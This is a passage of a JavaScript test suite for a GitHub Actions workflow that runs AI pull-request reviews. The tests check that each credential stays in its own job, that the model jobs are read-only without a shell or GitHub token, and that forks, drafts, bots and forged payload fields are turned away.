"use strict";

// pr-review-cli.yml runs one review lane on run-claude-cli: the API key in
// the review-key job, the subscription token only in the review-subscription
// job after an exact handoff or with no key, and every write in a status job
// with no model. In summary mode (shadow) no job may end red: the guardrails
// merge guard refuses a merge while any check on the head concluded
// failure, timed_out, cancelled, action_required, startup_failure or stale.

const assert = require("node:assert/strict");
const { spawnSync } = require("node:child_process");
const crypto = require("node:crypto");
const fs = require("node:fs");
const path = require("node:path");
const test = require("node:test");

const { cliArgs, readConfig } = require("../actions/run-claude-cli/lane.cjs");
const { evaluate } = require("./actions-expression.cjs");
const { pullRequestPage } = require("./scope-graphql-fake.cjs");
const { makeTemporaryDirectory } = require("./temporary-directories.cjs");
const { parseWorkflow } = require("./workflow-yaml.cjs");

const workflow = parseWorkflow(
  fs.readFileSync(
    path.join(__dirname, "..", "workflows", "pr-review-cli.yml"),
    "utf8",
  ),
);
const {
  "review-key": key,
  "review-subscription": subscription,
  "review-fallback": fallback,
  "publish-review": status,
} = workflow.jobs;
const step = (job, id) => job.steps.find((s) => s.id === id);
const LEVELS_DIR = path.join(__dirname, "..", "actions", "review-levels");
const AsyncFunction = Object.getPrototypeOf(async () => {}).constructor;

// A github-script step's script, run with `values` in its env (and from
// `cwd` when given) and `args` as its named parameters; the env and working
// directory are restored after. Returns the script's return value.
async function runScript(script, values, args, cwd) {
  const saved = Object.fromEntries(
    Object.keys(values).map((k) => [k, process.env[k]]),
  );
  const before = process.cwd();
  Object.assign(process.env, values);
  if (cwd) process.chdir(cwd);
  try {
    return await new AsyncFunction(...Object.keys(args), script)(
      ...Object.values(args),
    );
  } finally {
    if (cwd) process.chdir(before);
    for (const [k, v] of Object.entries(saved)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
  }
}

// Extracted composite actions for the five large review-leg steps.
const ACTION_SCRIPTS = {
  "$/.github/actions/resolve-review-scope": {
    file: path.join(
      __dirname,
      "..",
      "actions",
      "resolve-review-scope",
      "scope.cjs",
    ),
    kind: "cjs",
  },
  "$/.github/actions/build-review-diff": {
    file: path.join(__dirname, "..", "actions", "build-review-diff", "diff.sh"),
    kind: "sh",
  },
  "$/.github/actions/generate-review-chunks": {
    file: path.join(
      __dirname,
      "..",
      "actions",
      "generate-review-chunks",
      "split.sh",
    ),
    kind: "sh",
  },
  "$/.github/actions/build-review-prompt": {
    file: path.join(
      __dirname,
      "..",
      "actions",
      "build-review-prompt",
      "compose.cjs",
    ),
    kind: "cjs",
  },
  "$/.github/actions/collect-review-result": {
    file: path.join(
      __dirname,
      "..",
      "actions",
      "collect-review-result",
      "extract.cjs",
    ),
    kind: "cjs",
  },
};
const stepSource = (s) => {
  const action = ACTION_SCRIPTS[s?.uses];
  if (action) return fs.readFileSync(action.file, "utf8");
  return s?.with?.script ?? s?.run;
};
const bashArgs = (s) => {
  const action = ACTION_SCRIPTS[s?.uses];
  if (action?.kind === "sh") return [action.file];
  return ["-e", "-c", s.run];
};
async function runActionStep(s, values, args, cwd) {
  const action = ACTION_SCRIPTS[s?.uses];
  if (action?.kind === "cjs") {
    const saved = Object.fromEntries(
      Object.keys(values).map((k) => [k, process.env[k]]),
    );
    const before = process.cwd();
    Object.assign(process.env, values);
    if (cwd) process.chdir(cwd);
    try {
      return await require(action.file).run(args);
    } finally {
      if (cwd) process.chdir(before);
      for (const [k, v] of Object.entries(saved)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
    }
  }
  return runScript(s.with.script, values, args, cwd);
}

// git in `cwd`, failing the test on a non-zero exit; its trimmed stdout.
const git = (cwd, ...args) => {
  const result = spawnSync("git", args, { cwd, encoding: "utf8" });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout.trim();
};
// `text` at `file` under `root`, its directories made.
const writeAt = (root, file, text) => {
  fs.mkdirSync(path.dirname(path.join(root, file)), { recursive: true });
  fs.writeFileSync(path.join(root, file), text);
};
// An empty repository on main at origin/ in a new temporary directory.
function originRepo(prefix) {
  const dir = makeTemporaryDirectory(prefix);
  const origin = path.join(dir, "origin");
  fs.mkdirSync(origin);
  git(origin, "init", "--quiet", "--initial-branch=main");
  git(origin, "config", "user.email", "t@example.com");
  git(origin, "config", "user.name", "t");
  return { dir, origin };
}

// The shared credential step (select-model-credential), called as the leg
// jobs call it: `decide` is a leg job's first call, `handedOn` the job
// outputs its last call leaves for the next job.
const select = require("../actions/select-model-credential/select.cjs");
const decide = (leg, flags = {}) =>
  select.leg({ leg, role: "reviews", credentialSet: "true", ...flags });
const handedOn = (leg, flags = {}, launcher = {}) =>
  select.next({
    state: decide(leg, flags).outputs.state,
    handoff: launcher.handoff,
    handoffReason: launcher["handoff-reason"],
  });

const PR = {
  event_name: "pull_request",
  actor: "kyle-sexton",
  repository: "o/r",
  event: {
    sender: { id: 1 },
    pull_request: {
      state: "open",
      draft: false,
      head: { repo: { full_name: "o/r" } },
      user: { login: "kyle-sexton" },
    },
  },
};
const withPr = (change) => {
  const github = structuredClone(PR);
  change(github);
  return github;
};

test("only the subscription job references the OAuth token, only the key job the key, and the status job neither", () => {
  for (const [name, job] of Object.entries(workflow.jobs)) {
    const text = JSON.stringify(job);
    assert.equal(
      text.includes("secrets.CLAUDE_CODE_OAUTH_TOKEN"),
      name === "review-subscription",
      name,
    );
    assert.equal(
      text.includes("secrets.CLAUDE_API_KEY"),
      name === "review-key",
      name,
    );
  }
  const credentials = (job) =>
    Object.keys(step(job, "claude").with).filter((k) => /key|token/u.test(k));
  assert.deepEqual(credentials(key), ["api-key"]);
  assert.deepEqual(credentials(subscription), ["subscription-token"]);
  assert.deepEqual(credentials(fallback), ["fallback-token"]);
  // The fallback token's value reaches only the fallback job; the other
  // model jobs read only whether it is set.
  for (const [name, job] of Object.entries(workflow.jobs)) {
    assert.equal(
      JSON.stringify(job).includes(
        "secrets.FALLBACK_CLAUDE_CODE_OAUTH_TOKEN }}",
      ),
      name === "review-fallback",
      name,
    );
  }
  assert.equal(
    workflow.on.workflow_call.secrets.FALLBACK_CLAUDE_CODE_OAUTH_TOKEN.required,
    false,
  );
});

test("every model job tells its launcher whether the fallback token is set, never its value", () => {
  for (const job of [key, subscription, fallback]) {
    assert.equal(
      step(job, "credential").uses,
      "$/.github/actions/select-model-credential",
      job.name,
    );
    assert.equal(
      step(job, "credential").with["fallback-set"],
      `\${{ secrets.FALLBACK_CLAUDE_CODE_OAUTH_TOKEN != '' }}`,
      job.name,
    );
    assert.equal(
      step(job, "claude").with["fallback-ready"],
      `\${{ steps.credential.outputs.fallback-ready }}`,
      job.name,
    );
    // The reason of the chunk step that handed off: a later chunk runs
    // only when the one before it handed nothing on.
    const reason = (steps) =>
      evaluate(job.outputs["handoff-reason"], { steps });
    const off = (why) => ({
      outputs: { handoff: "true", "handoff-reason": why },
    });
    const on = { outputs: { handoff: "false" } };
    assert.equal(reason({ claude: off("limit-stop") }), "limit-stop", job.name);
    assert.equal(reason({ claude: on, chunks: off("auth") }), "auth", job.name);
  }
  const ready = (present) =>
    decide("subscription", { fallbackSet: present }).outputs["fallback-ready"];
  assert.equal(ready("true"), "true");
  for (const present of ["false", "", "True"]) {
    assert.equal(ready(present), "false", JSON.stringify(present));
  }
});

// A skipped job shows its `name:` unevaluated, so an expression there would
// show as the check name (ci-workflows#866). The caller job tells the lanes
// apart: `PR Review / Publish Review`, `PR Review Security / Publish Review`.
test("every job carries a literal name, the same in both lanes", () => {
  const names = Object.fromEntries(
    Object.entries(workflow.jobs).map(([id, job]) => [id, job.name]),
  );
  assert.deepEqual(names, {
    ...names,
    "check-kill-switch": "Check Kill Switch",
    "resolve-pull-request": "Resolve Pull Request",
    "check-key-credit": "Check Key Credit",
    "review-key": "Review Key",
    "review-subscription": "Review Subscription",
    "review-fallback": "Review Fallback",
    "publish-review": "Publish Review",
  });
  for (const [id, name] of Object.entries(names)) {
    assert.doesNotMatch(String(name ?? id), /\$\{\{/u, id);
  }
  // The hold step reads its own job's earlier runs by name: the current name,
  // and both names runs finished before a rename carry.
  const hold = status.steps.find((s) => s.env?.STATUS_JOB);
  assert.equal(hold?.env.STATUS_JOB, "Publish Review");
  assert.equal(hold?.env.STATUS_JOB_LEGACY, "Status,review-status");
});

test("the fallback job starts only after the subscription job succeeded and handed off exactly", () => {
  assert.deepEqual(fallback.needs, [
    "check-kill-switch",
    "resolve-pull-request",
    "check-key-credit",
    "review-key",
    "review-subscription",
  ]);
  // The subscription job's outputs, as its last step leaves them.
  const starts = (outputs, keyResult = "success") =>
    Boolean(
      evaluate(fallback.if, {
        github: PR,
        inputs: { "allowed-bot-sender-ids": "" },
        needs: {
          "review-key": { result: keyResult, outputs: {} },
          "review-subscription": { result: "success", outputs },
        },
      }),
    );
  const ready = { fallbackSet: "true" };
  const limit = { handoff: "true", "handoff-reason": "limit-stop" };
  assert.equal(starts(handedOn("subscription", ready, limit)), true);
  // After a credit skip of the key job too.
  assert.equal(starts(handedOn("subscription", ready, limit), "skipped"), true);
  for (const handoff of ["", "false", "True", "true ", "1"]) {
    assert.equal(
      starts(handedOn("subscription", ready, { ...limit, handoff })),
      false,
      JSON.stringify(handoff),
    );
  }
  // The next-leg step is the subscription job's last and runs only when
  // every step before it passed (no if:), so a failed, cancelled or skipped
  // subscription job leaves no next-leg and the fallback job never starts.
  assert.equal(subscription.steps.at(-2).id, "next");
  assert.equal(subscription.steps.at(-2).if, undefined);
  assert.equal(starts({}), false);
  // An empty subscription token hands on as an empty key does, but only to a
  // fallback token that is set (claude-code-plugins#13586).
  assert.equal(
    starts(handedOn("subscription", { credentialSet: "false", ...ready })),
    true,
  );
  assert.equal(
    starts(handedOn("subscription", { credentialSet: "false" })),
    false,
  );
  // A leg that never decided (the scope step skipped the review) hands on
  // nothing.
  assert.equal(starts(select.next({ state: "" })), false);
  // A fork, a draft or Dependabot never reaches it either.
  assert.equal(
    Boolean(
      evaluate(fallback.if, {
        github: withPr((g) => {
          g.event.pull_request.head.repo.full_name = "fork/r";
        }),
        inputs: { "allowed-bot-sender-ids": "" },
        needs: {
          "review-subscription": {
            result: "success",
            outputs: handedOn("subscription", ready, limit),
          },
        },
      }),
    ),
    false,
  );
  assert.doesNotMatch(fallback.if, /always\(\)|failure\(\)/u);
});

// The reason a leg runs comes from select-model-credential, which checks the
// previous leg's next-reason against report-lane-outcome's closed list.
const LEG_REASON = `\${{ steps.credential.outputs.fallback-reason }}`;

test("the fallback job repeats the subscription job's steps but for the credential and the fallback reason", () => {
  const strip = (steps, leg, secret, input, previous, standardsRef) =>
    steps.map((s) => {
      const copy = structuredClone(s);
      if (copy.id === "standards") {
        assert.equal(copy.with.ref, standardsRef);
        delete copy.with.ref;
      }
      if (copy.id === "credential") {
        assert.equal(copy.with.leg, leg);
        assert.equal(
          copy.with["credential-set"],
          `\${{ secrets.${secret} != '' }}`,
        );
        assert.equal(copy.with.reason, previous);
        delete copy.with.leg;
        delete copy.with["credential-set"];
        delete copy.with.reason;
      }
      if (copy.id === "claude" || copy.id === "chunks") {
        assert.equal(copy.with[input], `\${{ secrets.${secret} }}`);
        delete copy.with[input];
      }
      return copy;
    });
  assert.deepEqual(
    strip(
      fallback.steps,
      "fallback",
      "FALLBACK_CLAUDE_CODE_OAUTH_TOKEN",
      "fallback-token",
      `\${{ needs.review-subscription.outputs.next-reason }}`,
      `\${{ needs.review-subscription.outputs.standards-sha || needs.review-key.outputs.standards-sha || 'main' }}`,
    ),
    strip(
      subscription.steps,
      "subscription",
      "CLAUDE_CODE_OAUTH_TOKEN",
      "subscription-token",
      `\${{ needs.review-key.outputs.next-reason || needs.check-key-credit.outputs.next-reason || needs.check-key-credit.result == 'skipped' && 'no-key' || '' }}`,
      `\${{ needs.review-key.outputs.standards-sha || 'main' }}`,
    ),
  );
  for (const field of [
    "permissions",
    "outputs",
    "timeout-minutes",
    "cache-mode",
    "runs-on",
  ]) {
    assert.deepEqual(fallback[field], subscription[field], field);
  }
  assert.equal(
    step(fallback, "review-outcome").with["fallback-reason"],
    LEG_REASON,
  );
  assert.equal(
    step(subscription, "review-outcome").with["fallback-reason"],
    LEG_REASON,
  );
  // The subscription job's handoff reason reaches the fallback leg's record;
  // a reason the launcher cannot give a subscription leg hands on nothing.
  const reason = (handoffReason) =>
    decide("fallback", {
      reason: handedOn(
        "subscription",
        { fallbackSet: "true" },
        { handoff: "true", "handoff-reason": handoffReason },
      )["next-reason"],
    }).outputs["fallback-reason"];
  for (const known of ["limit-stop", "credit-stop", "auth"])
    assert.equal(reason(known), known);
  for (const forged of ["", "no-key", "Auth"])
    assert.equal(reason(forged), "", forged);
  // An empty subscription token with the fallback token set: no-key.
  assert.equal(
    decide("fallback", {
      reason: handedOn("subscription", {
        credentialSet: "false",
        fallbackSet: "true",
      })["next-reason"],
    }).outputs["fallback-reason"],
    "no-key",
  );
  // A forged next-reason never reaches the record.
  assert.equal(
    decide("fallback", { reason: "planted" }).outputs["fallback-reason"],
    "",
  );
});

test("the status job counts the fallback leg when it ran, else the subscription leg", async () => {
  assert.deepEqual(status.needs, [
    "resolve-pull-request",
    "review-key",
    "review-subscription",
    "review-fallback",
  ]);
  const pick = step(status, "token-leg");
  const names = status.steps.map((s) => s.id ?? s.name);
  assert.ok(names.indexOf("handoffs") < names.indexOf("token-leg"));
  assert.ok(names.indexOf("token-leg") < names.indexOf("publish"));
  assert.doesNotMatch(pick.with.script, /\$\{\{/u);
  const run = async (env) => {
    const outputs = {};
    const core = {
      setOutput: (k, v) => {
        outputs[k] = v;
      },
    };
    await runScript(pick.with.script, env, { require, core });
    return outputs;
  };
  const legs = {
    SUB_RESULT: "success",
    SUB_PRESENT: "true",
    SUB_FAILED: "true",
    SUB_CLASS: "rate-limit",
    SUB_VERDICT: "",
    SUB_REVIEW: "",
    SUB_TURNS: "1",
    FB_PRESENT: "true",
    FB_FAILED: "false",
    FB_CLASS: "",
    FB_VERDICT: "complete",
    FB_REVIEW: '{"findings":0}',
    FB_TURNS: "7",
  };
  const ran = await run({ ...legs, FB_RESULT: "success" });
  assert.deepEqual(
    [
      ran["leg-result"],
      ran.present,
      ran.failed,
      ran.class,
      ran.verdict,
      ran.review,
      ran.turns,
    ],
    ["success", "true", "false", "", "complete", '{"findings":0}', "7"],
  );
  for (const result of ["skipped", ""]) {
    const before = await run({ ...legs, FB_RESULT: result });
    assert.deepEqual(
      [before["leg-result"], before.failed, before.class, before.turns],
      ["success", "true", "rate-limit", "1"],
      JSON.stringify(result),
    );
  }
  for (const name of ["Publish the review", "Apply the hold"]) {
    const env = status.steps.find((s) => s.name === name).env;
    for (const field of [
      "RESULT",
      "PRESENT",
      "FAILED",
      "CLASS",
      "VERDICT",
      "REVIEW",
    ]) {
      assert.equal(
        env[`SUB_${field}`],
        `\${{ steps.token-leg.outputs.${field === "RESULT" ? "leg-result" : field.toLowerCase()} }}`,
        `${name} SUB_${field}`,
      );
    }
  }
  const handoffs = step(status, "handoffs");
  assert.equal(
    handoffs.env.FB_SHA256,
    `\${{ needs.review-fallback.outputs.handoff-sha256 }}`,
  );
  assert.match(
    handoffs.with.script,
    /\["review-fallback", "fb", env\.FB_SHA256\]/u,
  );
});

test("after a key-credit skip, publish reads the counted token leg's success, not no-outcome", async () => {
  // actions/github-script sets the step output `result` to the script's
  // return value after the script runs (src/main.ts:106 at the pinned sha),
  // so a script's own setOutput("result", ...) never reaches a later step.
  const { judge } = require("../actions/publish-review/publish.cjs");
  const pick = step(status, "token-leg");
  assert.equal(pick.with["result-encoding"] ?? "json", "json");
  const REVIEW =
    '{"findings":0,"coverage":{"read":1,"changed":1},"summary":"No findings.","comments":[]}';
  const ok = {
    PRESENT: "true",
    FAILED: "false",
    CLASS: "",
    VERDICT: "complete",
    REVIEW,
  };
  const legEnv = (prefix, values) =>
    Object.fromEntries(
      Object.entries(values).map(([k, v]) => [`${prefix}_${k}`, v]),
    );
  // The key job skipped by the key-credit window: every KEY_ value empty.
  for (const [label, env] of [
    [
      "subscription",
      { SUB_RESULT: "success", ...legEnv("SUB", ok), FB_RESULT: "skipped" },
    ],
    [
      "fallback",
      {
        SUB_RESULT: "success",
        ...legEnv("SUB", {
          ...ok,
          FAILED: "true",
          CLASS: "rate-limit",
          VERDICT: "",
        }),
        FB_RESULT: "success",
        ...legEnv("FB", ok),
      },
    ],
  ]) {
    const outputs = {};
    const core = {
      setOutput: (k, v) => {
        outputs[k] = v == null ? "" : String(v);
      },
    };
    const returned = await runScript(pick.with.script, env, { require, core });
    core.setOutput("result", JSON.stringify(returned));
    for (const name of ["Publish the review", "Apply the hold"]) {
      const stepEnv = status.steps.find((s) => s.name === name).env;
      const resolved = Object.fromEntries(
        Object.entries(stepEnv)
          .filter(([k]) => k.startsWith("SUB_") || k.startsWith("KEY_"))
          .map(([k, v]) => [
            k,
            String(
              evaluate(v, { steps: { "token-leg": { outputs } }, needs: {} }) ??
                "",
            ),
          ]),
      );
      assert.equal(resolved.SUB_RESULT, "success", `${label} ${name}`);
      const verdict = judge(resolved);
      assert.deepEqual(
        [verdict.ok, verdict.leg, verdict.review?.findings],
        [true, "SUB", 0],
        `${label} ${name}`,
      );
    }
  }
});

test("the model jobs cannot write and give the model no shell, GitHub token or second secret", () => {
  // Read-only actions lets the settled-threads and prior-findings steps read
  // lane runs' comment records; the model gets no token either way.
  for (const job of [key, subscription, fallback]) {
    assert.deepEqual(job.permissions, {
      actions: "read",
      contents: "read",
      issues: "read",
      "pull-requests": "read",
    });
    assert.equal(job["cache-mode"], "none");
    assert.equal(job["runs-on"], `\${{ inputs.runner }}`);
    const launcher = step(job, "claude");
    assert.equal(launcher.uses, "$/.github/actions/run-claude-cli");
    assert.equal(launcher.with["permission-mode"], "dontAsk");
    assert.deepEqual(launcher.with.tools.trim().split("\n"), [
      "Read",
      "Grep",
      "Glob",
      "Skill",
      "Agent",
    ]);
    assert.match(launcher.with["disallowed-tools"], /^Bash$/mu);
    assert.doesNotMatch(
      JSON.stringify(launcher),
      /github\.token|GITHUB_TOKEN|GH_TOKEN/u,
    );
    assert.deepEqual(Object.keys(launcher.env), [
      "CLAUDE_CODE_DISABLE_BACKGROUND_TASKS",
    ]);
  }
  // Read-only actions and checks let the hold step read its earlier runs'
  // cost notices (claude-code-plugins#9635); the only write stays
  // pull-requests.
  assert.deepEqual(status.permissions, {
    actions: "read",
    checks: "read",
    contents: "read",
    "pull-requests": "write",
  });
  for (const job of Object.values(workflow.jobs)) {
    assert.doesNotMatch(JSON.stringify(job), /id-token/u, job.name);
  }
  // The writing job runs no model and checks nothing out.
  assert.doesNotMatch(
    JSON.stringify(status.steps),
    /run-claude-cli|claude-code-action|actions\/checkout/u,
  );
});

test("each secret-bearing job turns away forks, drafts, Dependabot, unlisted bots and other events", () => {
  const passes = (job, github, inputs = {}, outputs = {}) =>
    Boolean(
      evaluate(job.if, {
        github,
        inputs: { "allowed-bot-sender-ids": "", ...inputs },
        needs: {
          "check-key-credit": { result: "success", outputs: {} },
          "review-key": {
            result: "success",
            outputs: {
              handoff: "true",
              "credential-present": "true",
              "next-leg": "subscription",
              ...outputs,
            },
          },
        },
      }),
    );
  for (const job of [workflow.jobs["check-key-credit"], key, subscription]) {
    assert.equal(passes(job, PR), true, job.name);
    const refused = [
      withPr((g) => {
        g.event.pull_request.head.repo.full_name = "fork/r";
      }),
      withPr((g) => {
        g.event.pull_request.draft = true;
      }),
      withPr((g) => {
        g.event.pull_request.state = "closed";
      }),
      withPr((g) => {
        g.event_name = "pull_request_target";
      }),
      withPr((g) => {
        g.actor = "dependabot[bot]";
      }),
      withPr((g) => {
        g.event.pull_request.user.login = "dependabot[bot]";
      }),
      withPr((g) => {
        g.actor = "some-app[bot]";
        g.event.sender.id = 7;
      }),
    ];
    for (const github of refused) {
      assert.equal(passes(job, github), false, JSON.stringify(github));
    }
    const bot = withPr((g) => {
      g.actor = "some-app[bot]";
      g.event.sender.id = 7;
    });
    assert.equal(passes(job, bot, { "allowed-bot-sender-ids": "5,7" }), true);
    assert.equal(passes(job, bot, { "allowed-bot-sender-ids": "5,,7" }), false);
    // Dependabot stays out even when a caller lists its id.
    const dependabot = withPr((g) => {
      g.actor = "dependabot[bot]";
      g.event.sender.id = 49699333;
    });
    assert.equal(
      passes(job, dependabot, { "allowed-bot-sender-ids": "49699333" }),
      false,
    );
  }
});

// A workflow_run caller's run: its event carries no pull_request, so the
// resolve-pull-request job's read (READ) stands in for it. A forged pull_request in
// the payload must never count.
const HEAD = "a".repeat(40);
const WR = {
  event_name: "workflow_run",
  actor: "kyle-sexton",
  repository: "o/r",
  event: {
    action: "completed",
    sender: { id: 1 },
    workflow_run: { head_sha: HEAD },
  },
};
const READ = {
  proceed: "true",
  number: "7",
  state: "open",
  draft: "false",
  "head-repo": "o/r",
  author: "kyle-sexton",
  "head-sha": HEAD,
  "head-ref": "feature",
  "base-sha": "b".repeat(40),
  "base-ref": "main",
  action: "synchronize",
};
const WR_INPUTS = { "pr-number": "7", "head-sha": HEAD };
const SECRET_JOBS = () => [
  workflow.jobs["check-key-credit"],
  key,
  subscription,
  fallback,
];
const reaches = (job, github, inputs, read, result = "success") =>
  Boolean(
    evaluate(job.if, {
      github,
      inputs: {
        "allowed-bot-sender-ids": "",
        "dispatcher-actor-ids": "",
        ...inputs,
      },
      needs: {
        "resolve-pull-request": { result, outputs: read },
        "check-key-credit": { result: "success", outputs: {} },
        "review-key": {
          result: "success",
          outputs: {
            handoff: "true",
            "credential-present": "true",
            "next-leg": "subscription",
          },
        },
        "review-subscription": {
          result: "success",
          outputs: { handoff: "true", "next-leg": "fallback" },
        },
      },
    }),
  );

test("a pull_request caller with no pr-number skips the resolve-pull-request job and every gate reads the event as before", () => {
  const read = workflow.jobs["resolve-pull-request"];
  for (const inputs of [{}, { "pr-number": "" }]) {
    assert.equal(Boolean(evaluate(read.if, { github: PR, inputs })), false);
    for (const job of SECRET_JOBS()) {
      assert.equal(reaches(job, PR, inputs, {}, "skipped"), true, job.name);
      // The event's own facts still turn a draft away.
      const draft = withPr((g) => {
        g.event.pull_request.draft = true;
      });
      assert.equal(reaches(job, draft, inputs, {}, "skipped"), false, job.name);
    }
  }
});

test("a workflow_run caller with pr-number reaches every secret-bearing job only on the pull request read's facts", () => {
  for (const job of SECRET_JOBS()) {
    assert.equal(reaches(job, WR, WR_INPUTS, READ), true, job.name);
    const refused = {
      "moved head": { ...READ, proceed: "false" },
      draft: { ...READ, draft: "true" },
      closed: { ...READ, state: "closed" },
      fork: { ...READ, "head-repo": "fork/r" },
      "deleted head repository": { ...READ, "head-repo": "" },
      dependabot: { ...READ, author: "dependabot[bot]" },
      "no read": {},
    };
    for (const [why, read] of Object.entries(refused)) {
      assert.equal(
        reaches(job, WR, WR_INPUTS, read),
        false,
        `${job.name}: ${why}`,
      );
    }
    // A failed or skipped read refuses whatever outputs it left.
    for (const result of ["failure", "skipped", "cancelled"]) {
      assert.equal(
        reaches(job, WR, WR_INPUTS, READ, result),
        false,
        `${job.name}: ${result}`,
      );
    }
    // A pull_request the payload claims counts for nothing.
    const forged = structuredClone(WR);
    forged.event.pull_request = structuredClone(PR.event.pull_request);
    assert.equal(
      reaches(job, forged, WR_INPUTS, { ...READ, draft: "true" }),
      false,
      job.name,
    );
    // workflow_run with no pr-number, and pr-number on any event but
    // workflow_run and workflow_dispatch, skip.
    assert.equal(reaches(job, WR, {}, READ), false, job.name);
    for (const event_name of ["pull_request", "pull_request_target", "push"]) {
      const other = withPr((g) => {
        g.event_name = event_name;
      });
      assert.equal(
        reaches(job, other, WR_INPUTS, READ),
        false,
        `${job.name}: ${event_name}`,
      );
    }
    // The actor and bot checks still apply.
    const dependabot = structuredClone(WR);
    dependabot.actor = "dependabot[bot]";
    assert.equal(reaches(job, dependabot, WR_INPUTS, READ), false, job.name);
    const bot = structuredClone(WR);
    bot.actor = "some-app[bot]";
    bot.event.sender.id = 7;
    assert.equal(reaches(job, bot, WR_INPUTS, READ), false, job.name);
    assert.equal(
      reaches(job, bot, { ...WR_INPUTS, "allowed-bot-sender-ids": "7" }, READ),
      true,
      job.name,
    );
  }
});

// A workflow_dispatch caller's run, dispatched with GITHUB_TOKEN by the
// caller's own workflow: GitHub records github-actions[bot] (user id
// 41898282) as the actor and sender.
const ACTIONS_BOT_ID = 41898282;
const WD = {
  event_name: "workflow_dispatch",
  actor: "github-actions[bot]",
  repository: "o/r",
  event: {
    sender: { id: ACTIONS_BOT_ID },
    inputs: { "pr-number": "7", "head-sha": HEAD },
  },
};
const WD_INPUTS = {
  ...WR_INPUTS,
  "dispatcher-actor-ids": String(ACTIONS_BOT_ID),
};

test("a workflow_dispatch caller with pr-number and a listed dispatcher reaches every secret-bearing job on the read's facts", () => {
  const read = workflow.jobs["resolve-pull-request"];
  assert.equal(
    Boolean(evaluate(read.if, { github: WD, inputs: WD_INPUTS })),
    true,
  );
  for (const job of SECRET_JOBS()) {
    assert.equal(reaches(job, WD, WD_INPUTS, READ), true, job.name);
    // A person who dispatches passes as on workflow_run, no list needed.
    const person = { ...structuredClone(WD), actor: "kyle-sexton" };
    person.event.sender.id = 1;
    assert.equal(reaches(job, person, WR_INPUTS, READ), true, job.name);
    // The read still decides: a moved head, a draft or a failed read skips.
    for (const [why, readOut, result] of [
      ["moved head", { ...READ, proceed: "false" }, "success"],
      ["draft", { ...READ, draft: "true" }, "success"],
      ["failed read", READ, "failure"],
    ]) {
      assert.equal(
        reaches(job, WD, WD_INPUTS, readOut, result),
        false,
        `${job.name}: ${why}`,
      );
    }
  }
});

test("on a workflow_dispatch run a bot passes the actor gate only by its id in dispatcher-actor-ids", () => {
  for (const job of SECRET_JOBS()) {
    // Each case passes the event gate (pr-number, a proceeding read), so a
    // refusal comes from the actor gate.
    const refused = {
      "no dispatcher-actor-ids": [WD, WR_INPUTS],
      "empty dispatcher-actor-ids": [
        WD,
        { ...WR_INPUTS, "dispatcher-actor-ids": "" },
      ],
      "doubled comma": [
        WD,
        { ...WR_INPUTS, "dispatcher-actor-ids": `${ACTIONS_BOT_ID},,5` },
      ],
      "leading comma": [
        WD,
        { ...WR_INPUTS, "dispatcher-actor-ids": `,${ACTIONS_BOT_ID}` },
      ],
      "another bot": [
        {
          ...structuredClone(WD),
          actor: "some-app[bot]",
          event: { sender: { id: 7 } },
        },
        WD_INPUTS,
      ],
      "dependabot listed": [
        {
          ...structuredClone(WD),
          actor: "dependabot[bot]",
          event: { sender: { id: 49699333 } },
        },
        { ...WR_INPUTS, "dispatcher-actor-ids": "49699333" },
      ],
      // The list is read on workflow_dispatch only.
      "workflow_run sender listed": [
        {
          ...structuredClone(WR),
          actor: "github-actions[bot]",
          event: { ...WR.event, sender: { id: ACTIONS_BOT_ID } },
        },
        WD_INPUTS,
      ],
    };
    for (const [why, [github, inputs]] of Object.entries(refused)) {
      assert.equal(
        reaches(job, github, inputs, READ),
        false,
        `${job.name}: ${why}`,
      );
    }
    assert.equal(
      reaches(
        job,
        WD,
        { ...WR_INPUTS, "dispatcher-actor-ids": `5,${ACTIONS_BOT_ID}` },
        READ,
      ),
      true,
      job.name,
    );
  }
});

test("dispatcher-actor-ids changes nothing for a pull_request caller", () => {
  const bot = withPr((g) => {
    g.actor = "github-actions[bot]";
    g.event.sender.id = ACTIONS_BOT_ID;
  });
  const listed = { "dispatcher-actor-ids": String(ACTIONS_BOT_ID) };
  for (const job of SECRET_JOBS()) {
    assert.equal(reaches(job, PR, listed, {}, "skipped"), true, job.name);
    assert.equal(reaches(job, bot, listed, {}, "skipped"), false, job.name);
    assert.equal(
      reaches(
        job,
        bot,
        { ...listed, "allowed-bot-sender-ids": String(ACTIONS_BOT_ID) },
        {},
        "skipped",
      ),
      true,
      job.name,
    );
  }
});

test("dispatcher-actor-ids reaches only the secret-bearing jobs' gates, never closing-issue or settled-thread trust", () => {
  const gates = new Set(SECRET_JOBS());
  for (const [name, job] of Object.entries(workflow.jobs)) {
    const { if: gate, ...rest } = job;
    assert.equal(
      JSON.stringify(rest).includes("dispatcher-actor-ids"),
      false,
      name,
    );
    assert.equal(
      /dispatcher-actor-ids/u.test(String(gate ?? "")),
      gates.has(job),
      name,
    );
  }
  const leg = key;
  assert.deepEqual(
    step(leg, "pr-context-trust").with,
    {
      actors: `\${{ steps.pr-context-fetch.outputs.actors || '[]' }}`,
      "allowed-author-ids": `\${{ inputs.allowed-author-ids }}`,
      "allowed-bot-sender-ids": `\${{ inputs.allowed-bot-sender-ids }}`,
    },
    leg.name,
  );
  assert.deepEqual(
    step(leg, "settled").with,
    {
      source: `\${{ runner.temp }}/claude-code-plugins`,
      "output-file": ".claude-lane/settled-threads.md",
      "pr-number": `\${{ inputs.pr-number && needs.resolve-pull-request.outputs.number || github.event.pull_request.number }}`,
      "head-sha": `\${{ inputs.pr-number && needs.resolve-pull-request.outputs.head-sha || github.event.pull_request.head.sha }}`,
      "base-sha": `\${{ inputs.pr-number && needs.resolve-pull-request.outputs.base-sha || github.event.pull_request.base.sha }}`,
      "head-ref": `\${{ inputs.pr-number && needs.resolve-pull-request.outputs.head-ref || github.event.pull_request.head.ref }}`,
    },
    leg.name,
  );
});

test("the resolve-pull-request job reads only a workflow_run or workflow_dispatch caller's pull request, holds no secret and cannot write", () => {
  const read = workflow.jobs["resolve-pull-request"];
  const runs = (github, inputs) =>
    Boolean(evaluate(read.if, { github, inputs }));
  assert.equal(runs(WR, WR_INPUTS), true);
  assert.equal(runs(WR, {}), false);
  assert.equal(
    runs(
      withPr((g) => (g.event_name = "pull_request_target")),
      WR_INPUTS,
    ),
    false,
  );
  assert.equal(read.needs, undefined);
  assert.deepEqual(read.permissions, { "pull-requests": "read" });
  assert.doesNotMatch(JSON.stringify(read), /secrets\./u);
  const s = step(read, "read");
  assert.equal(s.uses, "$/.github/actions/resolve-pull-request");
